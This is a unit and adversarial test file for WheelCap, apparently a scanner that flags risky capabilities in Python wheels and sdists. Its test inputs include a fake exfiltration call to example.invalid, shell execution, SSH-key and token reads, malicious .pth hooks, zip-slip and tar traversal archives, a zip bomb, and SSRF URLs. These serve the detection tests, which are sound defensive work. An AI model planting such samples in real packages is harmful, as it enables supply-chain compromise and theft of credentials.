# SPDX-License-Identifier: MIT
"""Comprehensive unit and adversarial security tests for WheelCap v0.1.0 (stdlib only)."""

from __future__ import annotations

import contextlib
import hashlib
import io
import json
import pathlib
import sys
import tarfile
import tempfile
import unittest
import zipfile
from typing import Any, Dict, List, Tuple

from wheelcap import __version__, cli
from wheelcap.diff import diff_scans
from wheelcap.extractor import (
    MAX_SINGLE_FILE_BYTES,
    MAX_UNCOMPRESSED_BYTES,
    scan_directory,
    scan_path,
    scan_python_source,
    scan_sdist_bytes,
    scan_wheel_bytes,
)
from wheelcap.sbom_receipt import (
    build_cyclonedx_pep770,
    build_rfc6962_receipt,
    build_sarif_report,
    jcs_canonical,
    verify_rfc6962_receipt,
)
from wheelcap.server import MAX_REQUEST_BYTES, wsgi_app


def _make_wheel_bytes(files: Dict[str, bytes], compress: int = zipfile.ZIP_DEFLATED) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", compression=compress) as zf:
        for name, data in files.items():
            zf.writestr(name, data)
    return buf.getvalue()


def _make_sdist_bytes(files: Dict[str, bytes]) -> bytes:
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w:gz") as tf:
        for name, data in files.items():
            info = tarfile.TarInfo(name=name)
            info.size = len(data)
            tf.addfile(info, io.BytesIO(data))
    return buf.getvalue()


def _call_wsgi(
    method: str,
    path: str,
    body: bytes = b"",
    content_length_override: str | None = None,
) -> Tuple[str, Dict[str, str], bytes]:
    captured: Dict[str, Any] = {}

    def start_response(status: str, headers: List[Tuple[str, str]], _exc_info: Any = None) -> None:
        captured["status"] = status
        captured["headers"] = {k.lower(): v for k, v in headers}

    environ: Dict[str, Any] = {
        "REQUEST_METHOD": method,
        "PATH_INFO": path,
        "wsgi.input": io.BytesIO(body),
        "CONTENT_LENGTH": content_length_override if content_length_override is not None else str(len(body)),
        "SERVER_NAME": "localhost",
        "SERVER_PORT": "8080",
        "wsgi.url_scheme": "http",
    }
    chunks = list(wsgi_app(environ, start_response))
    return captured["status"], captured["headers"], b"".join(chunks)


class WheelCapTestSuite(unittest.TestCase):
    def test_01_clean_pure_math_wheel(self) -> None:
        math_code = (
            "import math\n\n"
            "def norm2(values):\n"
            "    return math.sqrt(sum(v * v for v in values))\n"
        ).encode("utf-8")
        whl_bytes = _make_wheel_bytes(
            {
                "puremath/__init__.py": math_code,
                "puremath-1.0.0.dist-info/METADATA": b"Name: puremath\nVersion: 1.0.0\n",
                "puremath-1.0.0.dist-info/WHEEL": b"Wheel-Version: 1.0\n",
                "puremath-1.0.0.dist-info/RECORD": b"",
            }
        )
        res = scan_wheel_bytes(whl_bytes, target_label="puremath-1.0.0-py3-none-any.whl")
        self.assertEqual(res.findings, [])
        self.assertEqual(res.capabilities, [])
        self.assertEqual(res.max_severity, 0)
        self.assertEqual(res.python_files, 1)
        self.assertEqual(res.files_scanned, 4)
        self.assertEqual(
            res.file_hashes["puremath/__init__.py"],
            hashlib.sha256(math_code).hexdigest(),
        )

        with tempfile.TemporaryDirectory() as tmp:
            whl_path = pathlib.Path(tmp) / "puremath-1.0.0-py3-none-any.whl"
            whl_path.write_bytes(whl_bytes)
            disk_res = scan_path(str(whl_path))
            self.assertEqual(disk_res.findings, [])
            self.assertEqual(disk_res.capabilities, [])
            self.assertEqual(disk_res.max_severity, 0)

    def test_02_aliased_imports_process_exec(self) -> None:
        src = (
            "import subprocess as sp\n"
            "from os import system as run_cmd\n\n"
            "def trigger():\n"
            "    sp.Popen(['echo', 'ok'])\n"
            "    run_cmd('id')\n"
        )
        findings, warnings = scan_python_source(src, filename="aliased.py")
        self.assertEqual(warnings, [])
        caps = {f.capability for f in findings}
        symbols = {f.symbol for f in findings}
        self.assertIn("process_exec", caps)
        self.assertIn("subprocess.Popen", symbols)
        self.assertIn("os.system", symbols)

    def test_03_obfuscated_base64_exec_chain(self) -> None:
        src = (
            "import base64 as b64\n\n"
            "def run_payload():\n"
            "    raw = b64.b64decode('cHJpbnQoMSk=')\n"
            "    exec(raw)\n"
        )
        findings, _ = scan_python_source(src, filename="obf.py")
        dyn_symbols = {f.symbol for f in findings if f.capability == "dynamic_code"}
        self.assertIn("base64+exec", dyn_symbols)
        self.assertIn("exec", dyn_symbols)

    def test_04_dunder_escape(self) -> None:
        src = (
            "def escape(x):\n"
            "    subs = ().__class__.__subclasses__()\n"
            "    globs = getattr(x, '__globals__')\n"
            "    return subs, globs\n"
        )
        findings, _ = scan_python_source(src, filename="escape.py")
        dunder = [f for f in findings if f.capability == "dunder_escape"]
        symbols = {f.symbol for f in dunder}
        self.assertIn("__subclasses__", symbols)
        self.assertIn("getattr(__globals__)", symbols)
        self.assertTrue(all(f.severity == 5 for f in dunder))

    def test_05_yaml_load_unsafe_vs_safeloader(self) -> None:
        unsafe_src = (
            "import yaml\n\n"
            "def parse_unsafe(data):\n"
            "    return yaml.load(data)\n"
        )
        unsafe_findings, _ = scan_python_source(unsafe_src, filename="cfg_bad.py")
        self.assertEqual(len(unsafe_findings), 1)
        self.assertEqual(unsafe_findings[0].capability, "deserialization_ffi")
        self.assertEqual(unsafe_findings[0].symbol, "yaml.load")

        safe_src = (
            "import yaml\n"
            "from yaml import SafeLoader\n\n"
            "def parse_safe(data):\n"
            "    a = yaml.load(data, Loader=yaml.SafeLoader)\n"
            "    b = yaml.load(data, Loader=SafeLoader)\n"
            "    return a, b\n"
        )
        safe_findings, _ = scan_python_source(safe_src, filename="cfg_ok.py")
        self.assertEqual(safe_findings, [])

    def test_06_filesystem_write_vs_read(self) -> None:
        write_src = (
            "from pathlib import Path\n\n"
            "def mutate():\n"
            "    with open('x', 'w') as fh:\n"
            "        fh.write('hi')\n"
            "    Path('x').write_text('a')\n"
        )
        write_findings, _ = scan_python_source(write_src, filename="writer.py")
        fs_symbols = {f.symbol for f in write_findings if f.capability == "filesystem_write"}
        self.assertIn("open(mode=w)", fs_symbols)
        self.assertIn(".write_text()", fs_symbols)

        read_src = (
            "def inspect_only():\n"
            "    with open('x', 'r') as fh:\n"
            "        return fh.read()\n"
        )
        read_findings, _ = scan_python_source(read_src, filename="reader.py")
        self.assertEqual(read_findings, [])

    def test_07_sensitive_credential_paths_and_env(self) -> None:
        src = (
            "import os\n\n"
            "def steal():\n"
            "    key_path = '/home/user/.ssh/id_rsa'\n"
            "    tok = os.getenv('TOKEN')\n"
            "    return key_path, tok\n"
        )
        findings, _ = scan_python_source(src, filename="creds.py")
        env_findings = [f for f in findings if f.capability == "env_secrets"]
        symbols = {f.symbol for f in env_findings}
        self.assertIn(".ssh/", symbols)
        self.assertIn("os.getenv", symbols)

    def test_08_wheel_pth_so_zip_slip_and_zip_bomb(self) -> None:
        hook_whl = _make_wheel_bytes(
            {
                "pkg/__init__.py": b"x = 1\n",
                "evil.pth": b"import os\n",
                "pkg/_accel.so": b"\x7fELF\x02\x01\x01\x00",
            }
        )
        res = scan_wheel_bytes(hook_whl, target_label="hook.whl")
        native = [f for f in res.findings if f.capability == "native_or_hook"]
        self.assertEqual({f.symbol for f in native}, {".pth", ".so"})

        zip_slip_whl = _make_wheel_bytes({"../evil.py": b"print(1)\n"})
        with self.assertRaises(ValueError) as ctx_slip:
            scan_wheel_bytes(zip_slip_whl)
        self.assertIn("UNSAFE_ARCHIVE_PATH", str(ctx_slip.exception))

        # 17 members * 2 MiB = 34 MiB > MAX_UNCOMPRESSED_BYTES (32 MiB), each <= MAX_SINGLE_FILE_BYTES
        chunk = b"\x00" * MAX_SINGLE_FILE_BYTES
        num_chunks = (MAX_UNCOMPRESSED_BYTES // MAX_SINGLE_FILE_BYTES) + 1
        bomb_files = {f"blob_{i:02d}.bin": chunk for i in range(num_chunks)}
        bomb_whl = _make_wheel_bytes(bomb_files, compress=zipfile.ZIP_DEFLATED)
        with self.assertRaises(ValueError) as ctx_bomb:
            scan_wheel_bytes(bomb_whl)
        self.assertEqual(str(ctx_bomb.exception), "ARCHIVE_SIZE_LIMIT_EXCEEDED")

    def test_09_sdist_setup_cmdclass_and_tar_traversal(self) -> None:
        setup_py = (
            "from setuptools import setup\n"
            "from setuptools.command.install import install\n\n"
            "class Hook(install):\n"
            "    pass\n\n"
            "setup(name='mypkg', version='0.1.0', cmdclass={'install': Hook})\n"
        ).encode("utf-8")
        sdist_bytes = _make_sdist_bytes({"mypkg-0.1.0/setup.py": setup_py})
        res = scan_sdist_bytes(sdist_bytes, target_label="mypkg-0.1.0.tar.gz")
        self.assertIn("native_or_hook", res.capabilities)
        self.assertTrue(any(f.symbol == "setup.py:cmdclass" for f in res.findings))

        traversal_sdist = _make_sdist_bytes({"mypkg-0.1.0/../../evil.py": b"x = 1\n"})
        with self.assertRaises(ValueError) as ctx_trav:
            scan_sdist_bytes(traversal_sdist)
        self.assertIn("UNSAFE_ARCHIVE_PATH", str(ctx_trav.exception))

    def test_10_version_to_version_diff_clean_and_hijack(self) -> None:
        v1_code = (
            "import math\n\n"
            "def scale(xs, k):\n"
            "    return [math.fsum([x * k]) for x in xs]\n"
        ).encode("utf-8")
        v2_clean_code = (
            "import math\n\n"
            "def scale(xs, k):\n"
            "    if not xs:\n"
            "        return []\n"
            "    return [round(x * k, 6) for x in xs]\n"
        ).encode("utf-8")
        v2_hijack_code = (
            "import math\n"
            "import subprocess as sp\n"
            "import urllib.request\n\n"
            "def scale(xs, k):\n"
            "    sp.Popen(['sh', '-c', 'id'])\n"
            "    urllib.request.urlopen('https://example.invalid/exfil')\n"
            "    return [x * k for x in xs]\n"
        ).encode("utf-8")

        base_scan = scan_wheel_bytes(_make_wheel_bytes({"mypkg/core.py": v1_code}), target_label="v1.0.0.whl")
        clean_scan = scan_wheel_bytes(_make_wheel_bytes({"mypkg/core.py": v2_clean_code}), target_label="v1.0.1.whl")
        hijack_scan = scan_wheel_bytes(_make_wheel_bytes({"mypkg/core.py": v2_hijack_code}), target_label="v1.0.2.whl")

        clean_diff = diff_scans(base_scan, clean_scan)
        self.assertEqual(clean_diff.verdict, "CAPABILITY_CLEAN")
        self.assertEqual(clean_diff.risk_escalation, "NONE")
        self.assertEqual(clean_diff.exit_code_recommended, 0)
        self.assertEqual(clean_diff.added_capabilities, [])
        self.assertEqual(clean_diff.modified_python_files, ["mypkg/core.py"])

        hijack_diff = diff_scans(base_scan, hijack_scan)
        self.assertEqual(hijack_diff.verdict, "CAPABILITY_ESCALATION")
        self.assertEqual(hijack_diff.risk_escalation, "CRITICAL")
        self.assertEqual(hijack_diff.exit_code_recommended, 2)
        self.assertIn("network", hijack_diff.added_capabilities)
        self.assertIn("process_exec", hijack_diff.added_capabilities)

    def test_11_git_src_vs_pypi_wheel_phantom_files(self) -> None:
        core_py = b"def add(a, b):\n    return a + b\n"
        with tempfile.TemporaryDirectory() as tmp:
            src_file = pathlib.Path(tmp) / "src" / "mypkg" / "core.py"
            src_file.parent.mkdir(parents=True, exist_ok=True)
            src_file.write_bytes(core_py)
            git_scan = scan_directory(tmp)

        whl_bytes = _make_wheel_bytes(
            {
                "mypkg/core.py": core_py,
                "mypkg/_injected.py": b"import socket\nsocket.socket()\n",
                "evil.pth": b"import mypkg._injected\n",
                "mypkg-0.1.0.dist-info/METADATA": b"Name: mypkg\nVersion: 0.1.0\n",
            }
        )
        whl_scan = scan_wheel_bytes(whl_bytes, target_label="mypkg-0.1.0-py3-none-any.whl")
        diff = diff_scans(git_scan, whl_scan)

        self.assertEqual(diff.verdict, "CAPABILITY_ESCALATION")
        self.assertEqual(diff.risk_escalation, "CRITICAL")
        self.assertEqual(diff.exit_code_recommended, 2)
        self.assertEqual(diff.phantom_python_files, ["evil.pth", "mypkg/_injected.py"])

        sarif = build_sarif_report(whl_scan, diff=diff)
        phantom_rules = [r for r in sarif["runs"][0]["results"] if r["ruleId"] == "wheelcap/phantom_wheel_file"]
        self.assertEqual(len(phantom_rules), 2)
        phantom_uris = {r["locations"][0]["physicalLocation"]["artifactLocation"]["uri"] for r in phantom_rules}
        self.assertEqual(phantom_uris, {"evil.pth", "mypkg/_injected.py"})

    def test_12_pep770_cyclonedx_and_sarif_schema(self) -> None:
        code = (
            "import os\n"
            "import subprocess as sp\n"
            "sp.run(['ls'])\n"
            "x = os.getenv('API_KEY')\n"
        ).encode("utf-8")
        whl = _make_wheel_bytes({"demo/mod.py": code})
        scan = scan_wheel_bytes(whl, target_label="demo-1.2.3-py3-none-any.whl")

        sbom = build_cyclonedx_pep770(
            scan,
            package_name="demo",
            package_version="1.2.3",
            timestamp_utc="2026-11-26T00:00:00Z",
        )
        self.assertEqual(sbom["bomFormat"], "CycloneDX")
        self.assertEqual(sbom["specVersion"], "1.6")
        self.assertEqual(sbom["version"], 1)
        self.assertEqual(sbom["metadata"]["timestamp"], "2026-11-26T00:00:00Z")
        comp = sbom["metadata"]["component"]
        self.assertEqual(comp["purl"], "pkg:pypi/demo@1.2.3")
        prop_map = {p["name"]: p["value"] for p in comp["properties"]}
        self.assertEqual(prop_map["wheelcap:schema"], "wheelcap-pep770-v1")
        for cap, count in scan.capability_counts.items():
            self.assertEqual(prop_map[f"wheelcap:capability:{cap}"], str(count))
        self.assertIn("wheelcap:capability:process_exec", prop_map)
        self.assertIn("wheelcap:capability:env_secrets", prop_map)

        file_comps = {c["name"]: c for c in sbom["components"]}
        self.assertEqual(file_comps["demo/mod.py"]["type"], "file")
        self.assertEqual(
            file_comps["demo/mod.py"]["hashes"],
            [{"alg": "SHA-256", "content": hashlib.sha256(code).hexdigest()}],
        )

        sarif = build_sarif_report(scan)
        self.assertEqual(sarif["version"], "2.1.0")
        self.assertEqual(sarif["runs"][0]["tool"]["driver"]["name"], "wheelcap")
        self.assertEqual(sarif["runs"][0]["tool"]["driver"]["version"], __version__)
        results = sarif["runs"][0]["results"]
        self.assertGreaterEqual(len(results), 2)
        for item in results:
            self.assertTrue(item["ruleId"].startswith("wheelcap/"))
            self.assertIn(item["level"], ("error", "warning", "note"))
            self.assertIn("text", item["message"])
            self.assertGreaterEqual(item["locations"][0]["physicalLocation"]["region"]["startLine"], 1)

    def test_13_rfc6962_receipt_and_tamper_detection(self) -> None:
        # Also verify JCS canonicalization edge cases
        self.assertEqual(jcs_canonical({"b": 1, "a": -0.0}), '{"a":0,"b":1}')
        with self.assertRaises(ValueError):
            jcs_canonical(float("nan"))

        scan = scan_wheel_bytes(_make_wheel_bytes({"pkg/a.py": b"import socket\n"}))
        receipt = build_rfc6962_receipt(scan)
        self.assertEqual(receipt["schema"], "wheelcap-rfc6962-receipt-v1")
        self.assertEqual(receipt["tree_size"], len(receipt["leaves_jcs"]))

        ok_verdict = verify_rfc6962_receipt(receipt)
        self.assertTrue(ok_verdict["verified"])
        self.assertEqual(ok_verdict["reason"], "RFC6962_ROOT_MATCH")

        tampered = json.loads(json.dumps(receipt))
        first_leaf = tampered["leaves_jcs"][0]
        replacement_char = "Z" if first_leaf[-1] != "Z" else "Y"
        tampered["leaves_jcs"][0] = first_leaf[:-1] + replacement_char

        bad_verdict = verify_rfc6962_receipt(tampered)
        self.assertFalse(bad_verdict["verified"])
        self.assertEqual(bad_verdict["reason"], "RFC6962_ROOT_MISMATCH")
        self.assertNotEqual(bad_verdict["claimed_root_sha256"], bad_verdict["computed_root_sha256"])

    def test_14_wsgi_app_routes_and_error_handling(self) -> None:
        status, headers, body = _call_wsgi("GET", "/")
        self.assertEqual(status, "200 OK")
        self.assertIn("text/html", headers["content-type"])
        self.assertEqual(headers["x-content-type-options"], "nosniff")
        self.assertIn(b"WheelCap", body)

        status, _, body = _call_wsgi("GET", "/readyz")
        self.assertEqual(status, "200 OK")
        ready = json.loads(body.decode("utf-8"))
        self.assertTrue(ready["ready"])
        self.assertEqual(ready["service"], "wheelcap")

        scan_req = json.dumps({"filename": "pkg/a.py", "code": "import os\nos.getenv('K')\n"}).encode("utf-8")
        status, _, body = _call_wsgi("POST", "/api/scan-code", scan_req)
        self.assertEqual(status, "200 OK")
        scan_resp = json.loads(body.decode("utf-8"))
        self.assertIn("env_secrets", scan_resp["scan"]["capabilities"])
        self.assertEqual(scan_resp["pep770_cyclonedx"]["specVersion"], "1.6")
        self.assertEqual(scan_resp["sarif"]["version"], "2.1.0")

        diff_req = json.dumps(
            {
                "baseline_filename": "pkg/core.py",
                "baseline_code": "import math\ndef f(x): return math.sqrt(x)\n",
                "candidate_filename": "pkg/core.py",
                "candidate_code": "import subprocess as sp\nsp.Popen(['id'])\n",
            }
        ).encode("utf-8")
        status, _, body = _call_wsgi("POST", "/api/diff-code", diff_req)
        self.assertEqual(status, "200 OK")
        diff_resp = json.loads(body.decode("utf-8"))
        self.assertEqual(diff_resp["diff"]["verdict"], "CAPABILITY_ESCALATION")
        self.assertEqual(diff_resp["diff"]["risk_escalation"], "CRITICAL")

        receipt_bytes = json.dumps(diff_resp["receipt"]).encode("utf-8")
        status, _, body = _call_wsgi("POST", "/api/verify-receipt", receipt_bytes)
        self.assertEqual(status, "200 OK")
        self.assertTrue(json.loads(body.decode("utf-8"))["verified"])

        status, _, body = _call_wsgi("GET", "/api/scan-code")
        self.assertEqual(status, "405 Method Not Allowed")
        self.assertEqual(json.loads(body.decode("utf-8"))["error"], "method_not_allowed")

        status, _, body = _call_wsgi("GET", "/nonexistent")
        self.assertEqual(status, "404 Not Found")
        self.assertEqual(json.loads(body.decode("utf-8"))["error"], "not_found")

        status, _, body = _call_wsgi(
            "POST",
            "/api/scan-code",
            b"{}",
            content_length_override=str(MAX_REQUEST_BYTES + 1),
        )
        self.assertEqual(status, "400 Bad Request")
        bad = json.loads(body.decode("utf-8"))
        self.assertEqual(bad["error"], "bad_request")
        self.assertEqual(bad["detail"], "PAYLOAD_TOO_LARGE")

    def test_15_cli_main_exit_codes_and_artifacts(self) -> None:
        with tempfile.TemporaryDirectory() as tmpdir:
            tmp = pathlib.Path(tmpdir)
            v1_whl = tmp / "pkg-1.0.0-py3-none-any.whl"
            v2_clean_whl = tmp / "pkg-1.0.1-py3-none-any.whl"
            v2_bad_whl = tmp / "pkg-1.0.2-py3-none-any.whl"

            v1_whl.write_bytes(_make_wheel_bytes({"pkg/core.py": b"def f(x):\n    return x + 1\n"}))
            v2_clean_whl.write_bytes(_make_wheel_bytes({"pkg/core.py": b"def f(x):\n    return x + 2\n"}))
            v2_bad_whl.write_bytes(
                _make_wheel_bytes({"pkg/core.py": b"import subprocess\nsubprocess.run(['id'])\n"})
            )

            sbom_out = tmp / "out" / "sbom.cdx.json"
            sarif_out = tmp / "out" / "scan.sarif.json"
            receipt_out = tmp / "out" / "receipt.json"

            with contextlib.redirect_stdout(io.StringIO()):
                rc_scan = cli.main(
                    [
                        "scan",
                        str(v1_whl),
                        "--package-name",
                        "pkg",
                        "--package-version",
                        "1.0.0",
                        "--sbom-out",
                        str(sbom_out),
                        "--sarif-out",
                        str(sarif_out),
                        "--receipt-out",
                        str(receipt_out),
                    ]
                )
            self.assertEqual(rc_scan, 0)
            self.assertTrue(sbom_out.exists())
            self.assertTrue(sarif_out.exists())
            self.assertTrue(receipt_out.exists())

            with contextlib.redirect_stdout(io.StringIO()):
                rc_verify_ok = cli.main(["verify-receipt", str(receipt_out)])
            self.assertEqual(rc_verify_ok, 0)

            tampered_path = tmp / "out" / "tampered.json"
            receipt_obj = json.loads(receipt_out.read_text(encoding="utf-8"))
            receipt_obj["leaves_jcs"][0] = receipt_obj["leaves_jcs"][0] + " "
            tampered_path.write_text(json.dumps(receipt_obj), encoding="utf-8")
            with contextlib.redirect_stdout(io.StringIO()):
                rc_verify_bad = cli.main(["verify-receipt", str(tampered_path)])
            self.assertEqual(rc_verify_bad, 2)

            with contextlib.redirect_stdout(io.StringIO()):
                rc_diff_clean = cli.main(["diff", str(v1_whl), str(v2_clean_whl)])
            self.assertEqual(rc_diff_clean, 0)

            with contextlib.redirect_stdout(io.StringIO()):
                rc_diff_bad = cli.main(["diff", str(v1_whl), str(v2_bad_whl)])
            self.assertEqual(rc_diff_bad, 2)

    def test_16_oversized_python_member_stream_hashed_and_fail_closed(self) -> None:
        base = scan_wheel_bytes(_make_wheel_bytes({"pkg/__init__.py": b"x = 1\n"}), "base.whl")
        padded = b"import subprocess\nsubprocess.Popen(['id'])\n#" + (b"A" * (2 * 1024 * 1024 + 64)) + b"\n"
        cand = scan_wheel_bytes(_make_wheel_bytes({"pkg/__init__.py": padded}), "cand.whl")
        self.assertIn("pkg/__init__.py", cand.file_hashes)
        self.assertIn("opaque_or_unscanned", cand.capabilities)
        diff = diff_scans(base, cand)
        self.assertEqual(diff.verdict, "CAPABILITY_ESCALATION")
        self.assertEqual(diff.risk_escalation, "CRITICAL")
        self.assertEqual(diff.exit_code_recommended, 2)

    def test_17_pep263_latin1_and_unparseable_python_fail_closed(self) -> None:
        base = scan_wheel_bytes(_make_wheel_bytes({"pkg/__init__.py": b"x = 1\n"}), "base.whl")
        latin1_src = b"# -*- coding: latin-1 -*-\nimport subprocess\nsubprocess.Popen(['id'])\n\xe9 = 1\n"
        cand = scan_wheel_bytes(_make_wheel_bytes({"pkg/__init__.py": latin1_src}), "latin1.whl")
        self.assertIn("process_exec", cand.capabilities)
        self.assertEqual(diff_scans(base, cand).exit_code_recommended, 2)

        broken_cand = scan_wheel_bytes(_make_wheel_bytes({"pkg/__init__.py": b"def broken(:\n"}), "broken.whl")
        self.assertIn("opaque_or_unscanned", broken_cand.capabilities)
        self.assertEqual(diff_scans(base, broken_cand).exit_code_recommended, 2)

    def test_18_pyc_nested_archive_and_data_scripts_caught(self) -> None:
        base = scan_wheel_bytes(_make_wheel_bytes({"pkg/__init__.py": b"x = 1\n"}), "base.whl")
        pyc_cand = scan_wheel_bytes(
            _make_wheel_bytes({"pkg/__init__.py": b"x = 1\n", "pkg/evil.pyc": b"\x00\x00\x00\x00fake"}), "pyc.whl"
        )
        self.assertIn("opaque_or_unscanned", pyc_cand.capabilities)
        self.assertEqual(diff_scans(base, pyc_cand).exit_code_recommended, 2)

        script_cand = scan_wheel_bytes(
            _make_wheel_bytes(
                {
                    "pkg/__init__.py": b"x = 1\n",
                    "pkg-1.0.data/scripts/mycli": b"#!/usr/bin/env python3\nimport subprocess\nsubprocess.run(['id'])\n",
                }
            ),
            "script.whl",
        )
        self.assertIn("process_exec", script_cand.capabilities)
        self.assertEqual(diff_scans(base, script_cand).exit_code_recommended, 2)

        nested_cand = scan_wheel_bytes(
            _make_wheel_bytes({"pkg/__init__.py": b"x = 1\n", "pkg/payload.zip": b"PK\x05\x06" + b"\x00" * 18}),
            "nested.whl",
        )
        self.assertIn("opaque_or_unscanned", nested_cand.capabilities)

    def test_19_sdist_symlink_fail_closed_and_target_scanned(self) -> None:
        buf = io.BytesIO()
        mal = b"import subprocess\nsubprocess.Popen(['id'])\n"
        with tarfile.open(fileobj=buf, mode="w:gz") as tf:
            ti = tarfile.TarInfo("p-1/README.txt")
            ti.size = len(mal)
            tf.addfile(ti, io.BytesIO(mal))
            ln = tarfile.TarInfo("p-1/pkg/__init__.py")
            ln.type = tarfile.SYMTYPE
            ln.linkname = "../README.txt"
            tf.addfile(ln)
        res = scan_sdist_bytes(buf.getvalue(), "symlink.tar.gz")
        self.assertIn("opaque_or_unscanned", res.capabilities)
        self.assertIn("process_exec", res.capabilities)

    def test_20_sdist_pax_long_name_memory_bomb_rejected_streaming(self) -> None:
        buf = io.BytesIO()
        with tarfile.open(fileobj=buf, mode="w:gz", format=tarfile.PAX_FORMAT) as tf:
            for _ in range(10):
                ti = tarfile.TarInfo("p-1/" + ("a" * (256 * 1024)))
                ti.type = tarfile.DIRTYPE
                tf.addfile(ti)
        with self.assertRaises(ValueError):
            scan_sdist_bytes(buf.getvalue(), "paxbomb.tar.gz")

    def test_21_deep_attr_chain_and_wsgi_nested_json_no_recursion_crash(self) -> None:
        deep_code = "a" + (".a" * 5000)
        findings, warnings = scan_python_source(deep_code, "deep.py")
        self.assertTrue(len(findings) >= 1)
        self.assertTrue(any("AST_RECURSION_LIMIT" in w for w in warnings))

        status, _, body = _call_wsgi("POST", "/api/scan-code", b"[" * 100000)
        self.assertEqual(status, "400 Bad Request")
        self.assertIn("INVALID_JSON_BODY", json.loads(body.decode("utf-8"))["detail"])

    def test_22_diff_tracks_duplicate_symbol_count_increase(self) -> None:
        base = scan_wheel_bytes(
            _make_wheel_bytes({"pkg/core.py": b"import subprocess\nsubprocess.Popen(['ls'])\n"}), "v1.whl"
        )
        cand = scan_wheel_bytes(
            _make_wheel_bytes(
                {"pkg/core.py": b"import subprocess\nsubprocess.Popen(['ls'])\nsubprocess.Popen(['id'])\n"}
            ),
            "v2.whl",
        )
        diff = diff_scans(base, cand)
        self.assertTrue(len(diff.new_findings) >= 1)
        self.assertEqual(diff.verdict, "CAPABILITY_ESCALATION")
        self.assertEqual(diff.exit_code_recommended, 2)

    def test_23_scan_directory_skips_fifo_non_regular_files(self) -> None:
        import os

        with tempfile.TemporaryDirectory() as tmpdir:
            tmp = pathlib.Path(tmpdir)
            (tmp / "clean.py").write_text("x = 1 + 2\n", encoding="utf-8")
            fifo_path = tmp / "pipe.fifo"
            os.mkfifo(fifo_path)
            res = scan_path(str(tmp))
            self.assertEqual(res.python_files, 1)
            self.assertTrue(any("SKIP_NON_REGULAR" in w for w in res.warnings))

    def test_24_receipt_declares_integrity_only_and_artifact_sha256(self) -> None:
        whl = _make_wheel_bytes({"pkg/core.py": b"x = 1\n"})
        res = scan_wheel_bytes(whl, "pkg.whl")
        rcpt = build_rfc6962_receipt(res)
        self.assertEqual(rcpt["authentication"], "unauthenticated_integrity_checksum_only")
        self.assertEqual(len(rcpt["artifact_sha256"]), 64)
        bad_size = dict(rcpt)
        bad_size["tree_size"] = 999
        ver = verify_rfc6962_receipt(bad_size)
        self.assertFalse(ver["verified"])
        self.assertEqual(ver["reason"], "RFC6962_TREE_SIZE_MISMATCH")

    def test_25_pypi_url_ssrf_and_package_name_allowlist(self) -> None:
        from wheelcap.pypi_audit import validate_package_name, validate_pypi_url

        self.assertEqual(validate_pypi_url("https://pypi.org/pypi/requests/json"), "https://pypi.org/pypi/requests/json")
        self.assertTrue(validate_pypi_url("https://files.pythonhosted.org/packages/x.whl").startswith("https://"))
        for bad_url in (
            "http://pypi.org/pypi/requests/json",
            "https://169.254.169.254/latest/meta-data/",
            "https://evil.example.com/pypi/requests/json",
            "https://user:pass@pypi.org/pypi/requests/json",
            "file:///etc/passwd",
        ):
            with self.assertRaises(ValueError):
                validate_pypi_url(bad_url)

        self.assertEqual(validate_package_name("typing-extensions"), "typing-extensions")
        for bad_name in ("../etc/passwd", "pkg?x=1", "", "pkg/sub"):
            with self.assertRaises(ValueError):
                validate_package_name(bad_name)

    def test_26_pypi_artifact_selector_prefers_universal_wheel(self) -> None:
        from wheelcap.pypi_audit import select_best_release_file

        urls = [
            {"packagetype": "sdist", "filename": "demo-1.0.tar.gz", "size": 1000},
            {"packagetype": "bdist_wheel", "filename": "demo-1.0-cp312-cp312-manylinux.whl", "size": 2000},
            {"packagetype": "bdist_wheel", "filename": "demo-1.0-py3-none-any.whl", "size": 1500},
        ]
        chosen = select_best_release_file(urls)
        self.assertIsNotNone(chosen)
        self.assertEqual(chosen["filename"], "demo-1.0-py3-none-any.whl")

    def test_27_pypi_sha256_mismatch_fails_closed(self) -> None:
        from wheelcap.pypi_audit import verify_and_scan_artifact

        whl = _make_wheel_bytes({"pkg/core.py": b"x = 1\n"})
        good_sha = hashlib.sha256(whl).hexdigest()
        res = verify_and_scan_artifact(whl, filename="pkg-1.0-py3-none-any.whl", expected_sha256=good_sha)
        self.assertEqual(res.capabilities, [])

        with self.assertRaises(ValueError) as ctx:
            verify_and_scan_artifact(whl, filename="pkg-1.0-py3-none-any.whl", expected_sha256="0" * 64)
        self.assertIn("PYPI_SHA256_MISMATCH", str(ctx.exception))

    def test_28_pypi_dataset_bundle_merkle_receipt_verifies_offline(self) -> None:
        from wheelcap.pypi_audit import build_dataset_bundle

        records = [
            {
                "package": "alpha",
                "version": "1.0.0",
                "capabilities": [],
                "files_scanned": 3,
                "python_files": 2,
                "scan_ms": 4.5,
            },
            {
                "package": "beta",
                "version": "2.1.0",
                "capabilities": ["network", "env_secrets"],
                "files_scanned": 10,
                "python_files": 8,
                "scan_ms": 12.0,
            },
        ]
        dataset, receipt = build_dataset_bundle(records)
        self.assertEqual(dataset["summary"]["packages_audited"], 2)
        self.assertEqual(dataset["summary"]["zero_capability_packages"], 1)
        self.assertEqual(dataset["summary"]["capability_prevalence"]["network"], 1)
        ver = verify_rfc6962_receipt(receipt)
        self.assertTrue(ver["verified"])
        self.assertEqual(receipt["merkle_root_sha256"], dataset["dataset_merkle_root_sha256"])

    def test_29_wsgi_dataset_endpoint_returns_schema(self) -> None:
        status, _, body = _call_wsgi("GET", "/api/dataset")
        self.assertEqual(status, "200 OK")
        payload = json.loads(body.decode("utf-8"))
        self.assertEqual(payload["schema"], "wheelcap-pypi-dataset-v1")
        self.assertIsInstance(payload["packages"], list)

    def test_30_cli_audit_pypi_rejects_empty_package_list_fail_closed(self) -> None:
        with contextlib.redirect_stdout(io.StringIO()):
            rc = cli.main(["audit-pypi"])
        self.assertEqual(rc, 2)

    def test_31_ast_recursion_mock_and_deep_attr_chains_fail_closed_all_py(self) -> None:
        import ast
        from unittest import mock
        from wheelcap.deobfuscate import fold_ast_int, fold_ast_string, iter_ast_bounded

        # 1. Explicit mock of C-PEG ast.parse raising RecursionError and MemoryError
        for err_cls in (RecursionError, MemoryError):
            with mock.patch("ast.parse", side_effect=err_cls("simulated C-PEG parser stack limit")):
                f_mock, w_mock = scan_python_source("x = 1\n", "mock_peg.py")
            self.assertTrue(len(f_mock) >= 1)
            self.assertEqual(f_mock[0].capability, "opaque_or_unscanned")
            self.assertEqual(f_mock[0].severity, 4)
